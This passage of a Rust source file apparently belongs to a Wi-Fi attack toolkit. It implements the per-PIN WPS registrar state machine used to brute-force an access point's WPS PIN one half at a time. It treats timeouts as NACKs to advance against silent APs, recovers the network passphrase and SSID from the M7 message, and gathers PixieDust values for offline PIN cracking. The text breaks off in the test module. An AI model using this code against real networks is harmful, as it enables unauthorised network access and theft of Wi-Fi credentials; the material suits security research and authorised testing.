//! `WpsRegistrar`: the per-PIN EAP/WSC state machine (`campaigns/wps/registrar.py`).
//!
//! Drives one PIN attempt as an external WPS Registrar against an Enrollee (the
//! AP). Knows nothing about USB: it is handed a blocking [`WpsTransport`] and
//! builds/parses full 802.11 data frames via [`wifit3_protocol::wsc`]. The live
//! adapter ([`LiveTransport`](wifit3_wireless::station::LiveTransport)) wires
//! this to a [`WlanTransport`](wifit3_wireless::station::WlanTransport); tests
//! wire it to an in-process fake enrollee.
//!
//! The PIN halves, decided by what arrives after each message we send:
//!
//! ```text
//! after M4 :  M5  -> first half correct      NACK/EAP-FAIL/timeout -> FIRST_HALF_WRONG
//! after M6 :  M7  -> SUCCESS (extract PSK)    NACK/EAP-FAIL/timeout -> SECOND_HALF_WRONG
//! ```
//!
//! Timeout-as-NACK (reaver's default for the M5/M7 waits) lets the sweep advance
//! against APs that silently drop instead of NACKing.
//!
//! Typed differences from the baseline (plan §41.9):
//! - the baseline's `async` transport becomes the blocking [`WpsTransport`]
//!   trait; sends that fail with an `io::Error` become `PROTO_ERROR` outcomes
//!   instead of propagating an exception;
//! - the test-patched module-level `eapol_start_wait` becomes the
//!   [`WpsRegistrar::with_eapol_open_wait`] builder (the initial "wait for the
//!   AP to open EAP" window);
//! - `derive_psk` rejects non-ASCII PINs with a `WscPinError`, surfaced as a
//!   `PROTO_ERROR` outcome (the baseline hashes whatever bytes it is given);
//! - the M7 success log formats the PSK with Rust `Debug` (`Some("…")`) instead
//!   of Python `repr` — a log-only cosmetic difference;
//! - ported from the live project HEAD (`9f018fe2`), which postdates the audit
//!   baseline `64be4a3e`: the deauth detail reads `deauth (<reason>)` (the
//!   pinned baseline's `deauth: <reason>`), and upstream dropped the
//!   M5/M7-before-keys guards as unreachable — Rust keeps them as non-panicking
//!   `PROTO_ERROR` equivalents, since `Option` cannot flow into the builders
//!   as `None` the way Python would.

use std::collections::HashSet;
use std::io;
use std::time::{Duration, Instant};

use wifit3_crypto::dh::{DhError, dh_generate_keypair, dh_shared_secret, os_random};
use wifit3_crypto::wsc::{derive_keys, derive_psk};
use wifit3_crypto::{AUTHKEY_LEN, KEYWRAPKEY_LEN, NONCE_LEN, PSK_LEN, SECRET_NONCE_LEN};
use wifit3_protocol::deauth::reason_description;
use wifit3_protocol::eapol::LLC_SNAP_EAPOL;
use wifit3_protocol::wsc::{
    ATTR_CONFIG_ERROR, ATTR_E_HASH1, ATTR_E_HASH2, ATTR_ENCR_SETTINGS, ATTR_ENROLLEE_NONCE,
    ATTR_MAC_ADDR, ATTR_PUBLIC_KEY, DEV_PW_DEFAULT, ParsedEap, REGISTRAR_IDENTITY, WPS_M1, WPS_M2D,
    WPS_M3, WPS_M5, WPS_M7, WPS_WSC_NACK, WSC_MSG, WSC_NACK, build_data_frame, build_m2, build_m4,
    build_m6, build_wsc_nack, eap_identity_response, eap_wsc_response, eapol_start,
    extract_m7_credentials, parse_rx_frame, rf_band_for_channel,
};
use wifit3_types::text::displayable_ssid;
use wifit3_wireless::station::WpsTransport;

use crate::wps::pixie::PixieBundle;

/// Verdict of one PIN attempt (`PinResult`).
#[derive(Debug, Clone, Copy, PartialEq, Eq, Default)]
pub enum PinResult {
    #[default]
    Success,
    FirstHalfWrong,
    SecondHalfWrong,
    Timeout,
    /// Rejected before the M4 answer (e.g. locked).
    ProtoError,
    /// Cooperatively stopped mid-exchange (user Stop).
    Aborted,
}

impl PinResult {
    /// The baseline's enum value string.
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Success => "success",
            Self::FirstHalfWrong => "first_half_wrong",
            Self::SecondHalfWrong => "second_half_wrong",
            Self::Timeout => "timeout",
            Self::ProtoError => "proto_error",
            Self::Aborted => "aborted",
        }
    }
}

/// One attempt's full verdict (`AttemptOutcome`).
#[derive(Debug, Clone, Default, PartialEq)]
pub struct AttemptOutcome {
    pub result: PinResult,
    pub pin: String,
    /// Network Key recovered from M7, on SUCCESS.
    pub psk: Option<String>,
    pub ssid: Option<String>,
    pub detail: String,
    /// WSC `ATTR_CONFIG_ERROR` from a NACK: the AP's stated reason.
    pub config_error: Option<u16>,
    /// Did the AP start the WSC exchange (send M1) at all?
    pub reached_m1: bool,
    /// Result inferred from silence (timeout-as-NACK), not a real NACK.
    pub via_timeout: bool,
    /// AP actively refused external-registrar WPS (disassoc / persistent
    /// identity-stall), NOT mere silence.
    pub refused: bool,
    pub pixie: Option<PixieBundle>,
}

impl AttemptOutcome {
    /// The M5 reply says the first half is right.
    pub fn first_half_ok(&self) -> bool {
        matches!(self.result, PinResult::SecondHalfWrong | PinResult::Success)
    }
}

/// Human name for a WSC `ATTR_CONFIG_ERROR` code (`config_error_name`), so a
/// failure says *why*, not just "refused". 15 = the AP is telling us it's
/// locked; 18 is the closest thing to "wrong/rejected PIN". Which code(s)
/// actually mean "advance past this PIN" is AP-dependent and confirmed from
/// hardware before we key advancement off it.
pub fn config_error_name(code: Option<u16>) -> String {
    let Some(code) = code else {
        return "none".to_string();
    };
    let name = match code {
        0 => "No Error",
        1 => "OOB Interface Read Error",
        2 => "Decryption CRC Failure",
        3 => "2.4GHz chan not supported",
        4 => "5GHz chan not supported",
        5 => "Signal too weak",
        6 => "Network auth failure",
        7 => "Network assoc failure",
        8 => "No DHCP response",
        9 => "Failed DHCP config",
        10 => "IP address conflict",
        11 => "Couldn't reach Registrar",
        12 => "Multiple PBC sessions",
        13 => "Rogue activity suspected",
        14 => "Device busy",
        15 => "Setup Locked",
        16 => "Message Timeout",
        17 => "Registration Session Timeout",
        18 => "Device Password Auth Failure",
        other => {
            return format!("unknown(0x{other:02x})");
        }
    };
    name.to_string()
}

/// After this many EAP-Req/Identity with no M1, the AP is "stuck at identity"
/// (`_IDENTITY_STALL`).
pub const IDENTITY_STALL: usize = 8;

/// Seconds to wait for the AP to open EAP before sending EAPOL-Start
/// (`eapol_start_wait`): wpa_supplicant's startWhen, 1 s for a WPS 1.0 AP,
/// 2 s for 2.0 (eapol_supp_sm.c SUPP_PAE CONNECTING).
pub fn eapol_start_wait(wsc_2_0: bool) -> Duration {
    if wsc_2_0 { Duration::from_secs(2) } else { Duration::from_secs(1) }
}

/// Reason code (name) from a disassoc/deauth frame body, or `'?'` if too short
/// (`disassoc_reason`).
pub fn disassoc_reason(frame: &[u8]) -> String {
    if frame.len() < 26 {
        return "?".to_string();
    }
    let code = u16::from_le_bytes([frame[24], frame[25]]);
    reason_description(Some(code))
}

/// 802.11 management subtypes, so the WPS trace can name a frame the AP sends
/// us but that isn't WSC (a DISASSOC/DEAUTH = the AP kicking us; the rest are
/// the assoc handshake) (`_MGMT_SUBTYPES`).
const MGMT_SUBTYPES: [(u8, &str); 12] = [
    (0, "assoc-req"),
    (1, "assoc-resp"),
    (2, "reassoc-req"),
    (3, "reassoc-resp"),
    (4, "probe-req"),
    (5, "probe-resp"),
    (8, "beacon"),
    (9, "atim"),
    (10, "DISASSOC"),
    (11, "auth"),
    (12, "DEAUTH"),
    (13, "action"),
];

/// A short human name for a raw 802.11 frame (FC byte only)
/// (`describe_frame`): for the WPS conversation trace, so a non-WSC reply
/// (disassoc, data flood) is legible instead of silently dropped.
pub fn describe_frame(frame: &[u8]) -> String {
    let Some(&fc0) = frame.first() else {
        return "empty".to_string();
    };
    let ftype = (fc0 >> 2) & 0x3;
    let subtype = (fc0 >> 4) & 0xf;
    match ftype {
        0 => {
            let name = MGMT_SUBTYPES
                .iter()
                .find(|(id, _)| *id == subtype)
                .map_or(subtype.to_string(), |(_, name)| name.to_string());
            format!("mgmt/{name}")
        }
        1 => format!("ctrl/{subtype}"),
        2 => {
            if subtype < 8 {
                "data".to_string()
            } else {
                "qos-data".to_string()
            }
        }
        _ => format!("?/{ftype}.{subtype}"),
    }
}

fn hex_prefix(frame: &[u8]) -> String {
    let mut out = String::new();
    for byte in frame.iter().take(56) {
        out.push_str(&format!("{byte:02x}"));
    }
    out
}

fn contains_eapol(frame: &[u8]) -> bool {
    frame.windows(LLC_SNAP_EAPOL.len()).any(|window| window == LLC_SNAP_EAPOL)
}

/// The external-registrar side of one WPS PIN attempt.
pub struct WpsRegistrar<T: WpsTransport> {
    transport: T,
    bssid: Vec<u8>,
    our_mac: Vec<u8>,
    rf_bands: u8,
    wsc_2_0: bool,
    msg_timeout: Duration,
    eapol_start_timeout: Duration,
    overall_timeout: Duration,
    max_resends: usize,
    tx_ack: bool,
    ack_resends: usize,
    eapol_open_wait: Duration,
    should_stop: Box<dyn Fn() -> bool>,
    log: Box<dyn FnMut(String)>,
}

impl<T: WpsTransport> WpsRegistrar<T> {
    pub fn new(transport: T, bssid: &[u8], our_mac: &[u8], channel: u8, wsc_2_0: bool) -> Self {
        Self {
            transport,
            bssid: bssid.to_vec(),
            our_mac: our_mac.to_vec(),
            rf_bands: rf_band_for_channel(i32::from(channel)),
            wsc_2_0,
            msg_timeout: Duration::from_secs_f64(3.0),
            eapol_start_timeout: Duration::from_secs_f64(7.0),
            overall_timeout: Duration::from_secs_f64(25.0),
            max_resends: 2,
            tx_ack: false,
            ack_resends: 0,
            eapol_open_wait: eapol_start_wait(wsc_2_0),
            should_stop: Box::new(|| false),
            log: Box::new(|message| tracing::info!("{message}")),
        }
    }

    /// Per-message receive window override (the baseline's `msg_timeout`).
    pub fn with_msg_timeout(mut self, timeout: Duration) -> Self {
        self.msg_timeout = timeout;
        self
    }

    /// EAPOL-Start-to-first-reply window override (the baseline's
    /// `eapol_start_timeout`).
    pub fn with_eapol_start_timeout(mut self, timeout: Duration) -> Self {
        self.eapol_start_timeout = timeout;
        self
    }

    /// Whole-attempt deadline override (the baseline's `overall_timeout`).
    pub fn with_overall_timeout(mut self, timeout: Duration) -> Self {
        self.overall_timeout = timeout;
        self
    }

    /// In-session resend budget override (the baseline's `max_resends`).
    pub fn with_max_resends(mut self, resends: usize) -> Self {
        self.max_resends = resends;
        self
    }

    /// The initial "wait for the AP to open EAP" window (the baseline's
    /// test-patched `eapol_start_wait`).
    pub fn with_eapol_open_wait(mut self, wait: Duration) -> Self {
        self.eapol_open_wait = wait;
        self
    }

    /// Each M-frame waits for the AP's ACK and resends up to `ack_resends`
    /// times before moving on (the baseline's `tx_ack`/`ack_resends`).
    pub fn with_tx_ack(mut self, tx_ack: bool, ack_resends: usize) -> Self {
        self.tx_ack = tx_ack;
        self.ack_resends = ack_resends;
        self
    }

    /// Polled right after every RX wait so a user Stop / AP-switch aborts the
    /// exchange within one recv window.
    pub fn with_should_stop(mut self, should_stop: impl Fn() -> bool + 'static) -> Self {
        self.should_stop = Box::new(should_stop);
        self
    }

    /// Trace callback (the baseline's `log`, default `logger.info`).
    pub fn with_log(mut self, log: impl FnMut(String) + 'static) -> Self {
        self.log = Box::new(log);
        self
    }

    /// Run one full EAPOL-Start→M1..M7 exchange for `pin` (`try_pin`).
    pub fn try_pin(&mut self, pin: &str) -> AttemptOutcome {
        let (priv_key, pkr) = match dh_generate_keypair() {
            Ok(pair) => pair,
            Err(error) => return proto_error(pin, &error.to_string()),
        };
        let randoms: Result<_, DhError> = (|| {
            let nonce_r = os_random(NONCE_LEN)?;
            let uuid_r = os_random(16)?;
            let r_s1 = os_random(SECRET_NONCE_LEN)?;
            let r_s2 = os_random(SECRET_NONCE_LEN)?;
            Ok((nonce_r, uuid_r, r_s1, r_s2))
        })();
        let (nonce_r, uuid_r, r_s1, r_s2) = match randoms {
            Ok(values) => values,
            Err(error) => return proto_error(pin, &error.to_string()),
        };

        // Per-attempt session state.
        let mut reached_m1 = false;
        let mut pixie: Option<PixieBundle> = None;
        let mut pke: Option<Vec<u8>> = None;
        let mut nonce_e: Option<Vec<u8>> = None;
        let mut authkey: Option<[u8; AUTHKEY_LEN]> = None;
        let mut keywrapkey: Option<[u8; KEYWRAPKEY_LEN]> = None;
        let mut psk1: Option<[u8; PSK_LEN]> = None;
        let mut psk2: Option<[u8; PSK_LEN]> = None;
        let mut last_sent: Option<&'static str> = None;
        // Highest WSC message type handled. WSC never runs backward, so a
        // received message older than this is a stale (no-ACK) retransmit. We
        // answer the *current* stage (retry insurance) but ignore older ones,
        // rather than re-emitting a stale M2 after we've moved on to M4.
        let mut highest_mt: u8 = 0;
        // In-session resend budget; refreshed on each AP reply.
        let mut resends_left = self.max_resends;
        let mut identity_reqs = 0;
        // Distinct non-WSC frame kinds the AP sent (logged once each).
        let mut nonwsc_seen: HashSet<String> = HashSet::new();
        let mut last_1x_frame: Option<Vec<u8>> = None;

        let overall_deadline = Instant::now() + self.overall_timeout;
        let mut start_pending = true;
        let mut timeout = self.eapol_open_wait;
        while Instant::now() < overall_deadline {
            let remaining = overall_deadline.saturating_duration_since(Instant::now());
            let frame = self.transport.recv(timeout.min(remaining));
            if (self.should_stop)() {
                return aborted(pin, reached_m1, &pixie);
            }
            if frame.is_none() && start_pending {
                start_pending = false;
                if let Err(error) = self.send_1x(&mut last_1x_frame, &eapol_start()) {
                    return proto_error(pin, &error.to_string());
                }
                (self.log)(format!("[WPS] -> EAPOL-Start (pin {pin})"));
                timeout = self.eapol_start_timeout;
                continue;
            }
            if frame.as_ref().is_some_and(|frame| contains_eapol(frame)) {
                start_pending = false;
            }
            if !start_pending {
                timeout = self.msg_timeout;
            }
            let Some(frame) = frame else {
                // No reply in the window. Our injected frames land no-ACK/no-retry,
                // so the likeliest cause is a dropped frame (our last one never
                // reached the AP, or the AP's reply was lost). Resend the last
                // frame in-session (no MAC rotation) before inferring anything
                // from the silence.
                if resends_left > 0 && last_1x_frame.is_some() {
                    resends_left -= 1;
                    (self.log)(format!(
                        "[WPS] no reply (last_sent={}): resending in-session ({} left)",
                        last_sent.unwrap_or("start"),
                        resends_left
                    ));
                    if let Err(error) =
                        self.transport.send_no_wait(last_1x_frame.as_deref().unwrap_or(&[]))
                    {
                        return proto_error(pin, &error.to_string());
                    }
                    continue;
                }
                // Resends exhausted. After M4/M6 a silent drop is a half-wrong
                // verdict (reaver's timeout-as-NACK); an explicit NACK (logged
                // above, config_error set) is a real rejection. If a correct
                // first half ever reads as wrong via THIS line, the AP's M5 was
                // lost, not refused.
                if last_sent == Some("M4") {
                    (self.log)("[WPS] no reply after M4 → assuming first-half-wrong (timeout-as-NACK; an M5 may have been lost)".to_string());
                    return AttemptOutcome {
                        result: PinResult::FirstHalfWrong,
                        pin: pin.to_string(),
                        detail: "no reply after M4".to_string(),
                        via_timeout: true,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                if last_sent == Some("M6") {
                    (self.log)(
                        "[WPS] no reply after M6 → assuming second-half-wrong (timeout-as-NACK)"
                            .to_string(),
                    );
                    return AttemptOutcome {
                        result: PinResult::SecondHalfWrong,
                        pin: pin.to_string(),
                        detail: "no reply after M6".to_string(),
                        via_timeout: true,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                if identity_reqs >= IDENTITY_STALL {
                    return AttemptOutcome {
                        result: PinResult::Timeout,
                        pin: pin.to_string(),
                        detail: format!("stalled at ID {identity_reqs}x, no M1"),
                        refused: true,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                // Mere silence (not refused): name the WSC message we were still
                // waiting on.
                let awaiting = if !reached_m1 {
                    Some("M1")
                } else if highest_mt == WPS_M1 {
                    Some("M3")
                } else {
                    None
                };
                return AttemptOutcome {
                    result: PinResult::Timeout,
                    pin: pin.to_string(),
                    detail: match awaiting {
                        Some(awaiting) => format!("no reply to {awaiting}"),
                        None => "no reply".to_string(),
                    },
                    reached_m1,
                    pixie: pixie.clone(),
                    ..AttemptOutcome::default()
                };
            };

            let Some(parsed) = parse_rx_frame(&frame) else {
                // Not WSC. Log what the AP actually sent (once per kind) so a
                // non-WSC reply is legible instead of silently dropped: a mgmt
                // DISASSOC/DEAUTH is the AP kicking us off; an unparsable EAPOL
                // is a possibly-malformed M-message; a data flood is the AP
                // treating us as an associated client (IPv6/ARP/etc., not WPS).
                let kind = describe_frame(&frame);
                let is_eapol = contains_eapol(&frame);
                if is_eapol || !nonwsc_seen.contains(&kind) {
                    nonwsc_seen.insert(kind.clone());
                    let tag =
                        if is_eapol { format!("UNPARSED EAPOL/{kind}") } else { kind.clone() };
                    let extra = if kind == "mgmt/DISASSOC" || kind == "mgmt/DEAUTH" {
                        format!(" reason={}", disassoc_reason(&frame))
                    } else {
                        String::new()
                    };
                    (self.log)(format!(
                        "[WPS] <- {tag}{extra} from AP ({}B): {}",
                        frame.len(),
                        hex_prefix(&frame)
                    ));
                }
                if kind == "mgmt/DISASSOC" || kind == "mgmt/DEAUTH" {
                    // The association is gone: resending into it only earns more
                    // class-2/3 kicks, and no PIN verdict can be read off a dead
                    // link. Before M1 this is the AP refusing an external
                    // registrar outright.
                    let name = kind.strip_prefix("mgmt/").unwrap_or(&kind).to_lowercase();
                    return AttemptOutcome {
                        result: PinResult::Timeout,
                        pin: pin.to_string(),
                        detail: format!("{name} ({})", disassoc_reason(&frame)),
                        refused: !reached_m1,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                continue;
            };

            if parsed.is_identity_request {
                if highest_mt == 0 {
                    // Ignore identity retransmits once WSC starts.
                    identity_reqs += 1;
                    if identity_reqs == 1 {
                        (self.log)(format!(
                            "[WPS] <- EAP-Req/Identity (id {}); -> Identity response",
                            parsed.eap_id
                        ));
                    } else if identity_reqs == IDENTITY_STALL {
                        (self.log)("[WPS] AP re-requested Identity 8x without reaching M1. It may require a link-layer ACK we don't send (auto-ACK); still answering".to_string());
                    }
                    if let Err(error) = self.send_1x(
                        &mut last_1x_frame,
                        &eap_identity_response(parsed.eap_id, REGISTRAR_IDENTITY),
                    ) {
                        return proto_error(pin, &error.to_string());
                    }
                }
                continue;
            }

            if parsed.is_eap_failure || parsed.wsc_msg_type == WPS_WSC_NACK {
                // De-swallow the AP's stated reason. A NACK is the AP
                // *answering* with a config-error code (≠ silence); a timeout is
                // "AP didn't respond".
                let config_error = parsed
                    .attrs
                    .get(&ATTR_CONFIG_ERROR)
                    .and_then(|raw| raw.get(..2))
                    .map(|pair| u16::from_be_bytes([pair[0], pair[1]]));
                let kind = if parsed.is_eap_failure { "EAP-FAIL" } else { "WSC_NACK" };
                (self.log)(format!(
                    "[WPS] <- {kind} config_error={} (last_sent={})",
                    config_error_name(config_error),
                    last_sent.unwrap_or("None")
                ));
                if last_sent == Some("M4") {
                    return AttemptOutcome {
                        result: PinResult::FirstHalfWrong,
                        pin: pin.to_string(),
                        detail: "NACK after M4".to_string(),
                        config_error,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                if last_sent == Some("M6") {
                    return AttemptOutcome {
                        result: PinResult::SecondHalfWrong,
                        pin: pin.to_string(),
                        detail: "NACK after M6".to_string(),
                        config_error,
                        reached_m1,
                        pixie: pixie.clone(),
                        ..AttemptOutcome::default()
                    };
                }
                // An EAP-Failure before M1 is the AP's authenticator refusing an
                // external registrar (locked / no AP PIN), not an in-protocol
                // NACK.
                return AttemptOutcome {
                    result: PinResult::ProtoError,
                    pin: pin.to_string(),
                    detail: format!("{kind} before PIN answer"),
                    config_error,
                    refused: parsed.is_eap_failure && !reached_m1,
                    reached_m1,
                    pixie: pixie.clone(),
                    ..AttemptOutcome::default()
                };
            }

            let mt = parsed.wsc_msg_type;
            if mt != 0 && mt < highest_mt {
                // Stale retransmit of a stage we've already passed. Surfaced
                // because a real M5 (0x09) dropped here would read as a false
                // first-half-wrong.
                (self.log)(format!(
                    "[WPS] <- stale msg_type=0x{mt:02x} (< 0x{highest_mt:02x}), dropping (last_sent={})",
                    last_sent.unwrap_or("None")
                ));
                continue;
            }
            if matches!(mt, WPS_M1 | WPS_M3 | WPS_M5 | WPS_M7) {
                highest_mt = mt;
                // AP advanced a stage → fresh resend budget.
                resends_left = self.max_resends;
            }

            if mt == WPS_M1 {
                reached_m1 = true; // the AP is talking WSC, whatever happens next
                pke = parsed.attrs.get(&ATTR_PUBLIC_KEY).cloned();
                nonce_e = parsed.attrs.get(&ATTR_ENROLLEE_NONCE).cloned();
                let mac_e =
                    parsed.attrs.get(&ATTR_MAC_ADDR).cloned().unwrap_or_else(|| self.bssid.clone());
                let (Some(pke), Some(nonce_e)) = (pke.clone(), nonce_e.clone()) else {
                    return proto_error(pin, "M1 missing PKe/nonce");
                };
                let shared = dh_shared_secret(&pke, &priv_key);
                let (derived_authkey, derived_keywrapkey, _) =
                    derive_keys(&shared, &nonce_e, &mac_e, &nonce_r);
                let (derived_psk1, derived_psk2) = match derive_psk(&derived_authkey, pin) {
                    Ok(psk) => psk,
                    Err(error) => return proto_error(pin, &error.to_string()),
                };
                authkey = Some(derived_authkey);
                keywrapkey = Some(derived_keywrapkey);
                psk1 = Some(derived_psk1);
                psk2 = Some(derived_psk2);
                let m2 = build_m2(
                    &nonce_e,
                    &nonce_r,
                    &uuid_r,
                    &pkr,
                    &derived_authkey,
                    &parsed.raw_wsc_attrs,
                    self.rf_bands,
                    self.wsc_2_0,
                    DEV_PW_DEFAULT,
                );
                if let Err(error) =
                    self.send_1x(&mut last_1x_frame, &eap_wsc_response(parsed.eap_id, WSC_MSG, &m2))
                {
                    return proto_error(pin, &error.to_string());
                }
                (self.log)(format!(
                    "[WPS] <- M1 (id {}, {}B); -> M2",
                    parsed.eap_id,
                    parsed.raw_wsc_attrs.len()
                ));
            } else if mt == WPS_M3 {
                let Some(authkey) = authkey else {
                    return proto_error(pin, "M3 before keys");
                };
                let e_hash1 = parsed.attrs.get(&ATTR_E_HASH1).cloned();
                let e_hash2 = parsed.attrs.get(&ATTR_E_HASH2).cloned();
                if let (Some(e_hash1), Some(e_hash2)) = (e_hash1, e_hash2) {
                    // The M3 facts for offline PixieDust recovery.
                    pixie = Some(PixieBundle {
                        pke: pke.clone().unwrap_or_default(),
                        pkr: pkr.clone(),
                        e_hash1,
                        e_hash2,
                        e_nonce: nonce_e.clone().unwrap_or_default(),
                        authkey: authkey.to_vec(),
                    });
                }
                // M3 always follows M1 (which set every key below); an M3 before
                // M1 returned on the authkey check above.
                let m4 = build_m4(
                    nonce_e.as_deref().unwrap_or(&[]),
                    &r_s1,
                    &r_s2,
                    &psk1.unwrap_or([0u8; PSK_LEN]),
                    &psk2.unwrap_or([0u8; PSK_LEN]),
                    pke.as_deref().unwrap_or(&[]),
                    &pkr,
                    &authkey,
                    &keywrapkey.unwrap_or([0u8; KEYWRAPKEY_LEN]),
                    &parsed.raw_wsc_attrs,
                    self.wsc_2_0,
                );
                let m4 = match m4 {
                    Ok(m4) => m4,
                    Err(error) => return proto_error(pin, &error.to_string()),
                };
                if let Err(error) =
                    self.send_1x(&mut last_1x_frame, &eap_wsc_response(parsed.eap_id, WSC_MSG, &m4))
                {
                    return proto_error(pin, &error.to_string());
                }
                last_sent = Some("M4");
                (self.log)(format!(
                    "[WPS] <- M3 (id {}); -> M4 (revealing R-S1, testing first half)",
                    parsed.eap_id
                ));
            } else if mt == WPS_M5 {
                let Some(authkey) = authkey else {
                    return proto_error(pin, "M5 before keys");
                };
                // First half accepted. Reveal R-S2 in M6 to test the second half.
                let m6 = build_m6(
                    nonce_e.as_deref().unwrap_or(&[]),
                    &r_s2,
                    &authkey,
                    &keywrapkey.unwrap_or([0u8; KEYWRAPKEY_LEN]),
                    &parsed.raw_wsc_attrs,
                    self.wsc_2_0,
                );
                let m6 = match m6 {
                    Ok(m6) => m6,
                    Err(error) => return proto_error(pin, &error.to_string()),
                };
                if let Err(error) =
                    self.send_1x(&mut last_1x_frame, &eap_wsc_response(parsed.eap_id, WSC_MSG, &m6))
                {
                    return proto_error(pin, &error.to_string());
                }
                last_sent = Some("M6");
                (self.log)(format!(
                    "[WPS] <- M5 (id {}) -> first half CORRECT; -> M6 (testing second half)",
                    parsed.eap_id
                ));
            } else if mt == WPS_M7 {
                if authkey.is_none() {
                    return proto_error(pin, "M7 before keys");
                }
                let keywrapkey = keywrapkey.unwrap_or([0u8; KEYWRAPKEY_LEN]);
                let (ssid, psk) = extract_psk(&parsed, &keywrapkey);
                (self.log)(format!("[WPS] <- M7 (id {}) -> SUCCESS; PSK={psk:?}", parsed.eap_id));
                // Tear the session down politely (best-effort).
                let nack = build_wsc_nack(nonce_e.as_deref().unwrap_or(&[]), &nonce_r, 0);
                if let Err(error) = self
                    .send_1x(&mut last_1x_frame, &eap_wsc_response(parsed.eap_id, WSC_NACK, &nack))
                {
                    return proto_error(pin, &error.to_string());
                }
                return AttemptOutcome {
                    result: PinResult::Success,
                    pin: pin.to_string(),
                    psk,
                    ssid,
                    reached_m1,
                    pixie: pixie.clone(),
                    ..AttemptOutcome::default()
                };
            } else if mt == WPS_M2D {
                // M2D or unexpected: treat as a setup rejection (often a lock).
                return proto_error(pin, "M2D (AP has no registrar)");
            } else {
                (self.log)(format!("[WPS] <- unexpected msg_type=0x{mt:02x}, ignoring"));
                continue;
            }
        }

        AttemptOutcome {
            result: PinResult::Timeout,
            pin: pin.to_string(),
            detail: "no reply (stalled)".to_string(),
            reached_m1,
            pixie: pixie.clone(),
            ..AttemptOutcome::default()
        }
    }

    fn send_1x(&mut self, last: &mut Option<Vec<u8>>, payload_1x: &[u8]) -> io::Result<()> {
        let frame = build_data_frame(&self.bssid, &self.our_mac, &self.bssid, payload_1x);
        *last = Some(frame.clone());
        if self.tx_ack {
            let landed = self.transport.send_until_ack(&frame, self.ack_resends)?;
            if !landed {
                (self.log)(format!(
                    "[WPS] -> frame un-ACKed after {} sends (AP not hearing us)",
                    self.ack_resends + 1
                ));
            }
        } else {
            self.transport.send_no_wait(&frame)?;
        }
        Ok(())
    }
}

fn extract_psk(parsed: &ParsedEap, keywrapkey: &[u8]) -> (Option<String>, Option<String>) {
    let Some(enc) = parsed.attrs.get(&ATTR_ENCR_SETTINGS) else {
        return (None, None);
    };
    let Some(creds) = extract_m7_credentials(enc, keywrapkey) else {
        return (None, None);
    };
    let ssid =
        creds.get("ssid").filter(|bytes| !bytes.is_empty()).map(|bytes| displayable_ssid(bytes));
    let psk = creds
        .get("network_key")
        .filter(|bytes| !bytes.is_empty())
        .map(|bytes| String::from_utf8_lossy(bytes).into_owned());
    (ssid, psk)
}

fn proto_error(pin: &str, detail: &str) -> AttemptOutcome {
    AttemptOutcome {
        result: PinResult::ProtoError,
        pin: pin.to_string(),
        detail: detail.to_string(),
        ..AttemptOutcome::default()
    }
}

fn aborted(pin: &str, reached_m1: bool, pixie: &Option<PixieBundle>) -> AttemptOutcome {
    AttemptOutcome {
        result: PinResult::Aborted,
        pin: pin.to_string(),
        detail: "stopped".to_string(),
        reached_m1,
        pixie: pixie.clone(),
        ..AttemptOutcome::default()
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::collections::VecDeque;
    use std::sync::{Arc, Condvar, Mutex};

    use wifit3_crypto::wsc::{authenticator, e_or_r_hash, key_wrap_authenticator};
    use wifit3_crypto::{aes128_cbc_decrypt, aes128_cbc_encrypt, pkcs5_pad, pkcs5_unpad};
    use wifit3_protocol::wsc::{
        ATTR_AUTHENTICATOR, ATTR_E_SNONCE1, ATTR_E_SNONCE2, ATTR_KEY_WRAP_AUTH, ATTR_MSG_TYPE,
        ATTR_NETWORK_KEY, ATTR_R_HASH1, ATTR_R_HASH2, ATTR_R_SNONCE1, ATTR_R_SNONCE2,
        ATTR_REGISTRAR_NONCE, ATTR_SSID, ATTR_VERSION, DOT1X_TYPE_EAP_PACKET,
        DOT1X_TYPE_EAPOL_START, DOT1X_VERSION, EAP_FAILURE, EAP_REQUEST, EAP_RESPONSE,
        EAP_TYPE_EXPANDED, EAP_TYPE_IDENTITY, WFA_VENDOR_ID, WFA_VENDOR_TYPE_SIMPLECONFIG, WPS_M2,
        WPS_M4, WPS_M6, parse_tlvs, tlv, tlv_u8,
    };

    use crate::wps::pixie::{PixieConfig, PixieMode, recover_pin_with};

    const BSSID: [u8; 6] = [0x34, 0x21, 0x09, 0x00, 0x01, 0xFF];
    const STA: [u8; 6] = [0x02, 0xaa, 0xbb, 0xcc, 0xdd, 0xee];
    /// AP-as-enrollee uses its BSSID as its MAC.
    const MAC_E: [u8; 6] = BSSID;
    const CHANNEL: u8 = 6;
    const WSC_2_0: bool = false;

    /// Loopback transport: sends land in `tx` (and drive the optional
    /// responder, the in-process fake enrollee), `recv` pops `rx` honouring
    /// its timeout (the baseline's `asyncio.wait_for` on a Queue).
    type TxQueue = Arc<Mutex<Vec<Vec<u8>>>>;
    type RxQueue = Arc<Mutex<VecDeque<Vec<u8>>>>;
    type Responder<'a> = Box<dyn FnMut(&[u8]) -> Vec<Vec<u8>> + 'a>;

    struct QueueTransport<'a> {
        tx: TxQueue,
        rx: RxQueue,
        ready: Arc<Condvar>,
        responder: Option<Responder<'a>>,
    }

    impl<'a> QueueTransport<'a> {
        fn new() -> (TxQueue, RxQueue, Self) {
            let tx: TxQueue = Arc::default();
            let rx: RxQueue = Arc::default();
            let transport = Self {
                tx: Arc::clone(&tx),
                rx: Arc::clone(&rx),
                ready: Arc::default(),
                responder: None,
            };
            (tx, rx, transport)
        }

        fn with_responder(
            responder: impl FnMut(&[u8]) -> Vec<Vec<u8>> + 'a,
        ) -> (TxQueue, RxQueue, Self) {
            let (tx, rx, mut transport) = Self::new();
            transport.responder = Some(Box::new(responder));
            (tx, rx, transport)
        }

        fn prequeue(&self, frames: Vec<Vec<u8>>) {
            let mut rx = self.rx.lock().unwrap();
            rx.extend(frames);
            drop(rx);
            self.ready.notify_all();
        }

        fn push_reply(&mut self, replies: Vec<Vec<u8>>) {
            let mut rx = self.rx.lock().unwrap();
            rx.extend(replies);
            drop(rx);
            self.ready.notify_all();
        }
    }

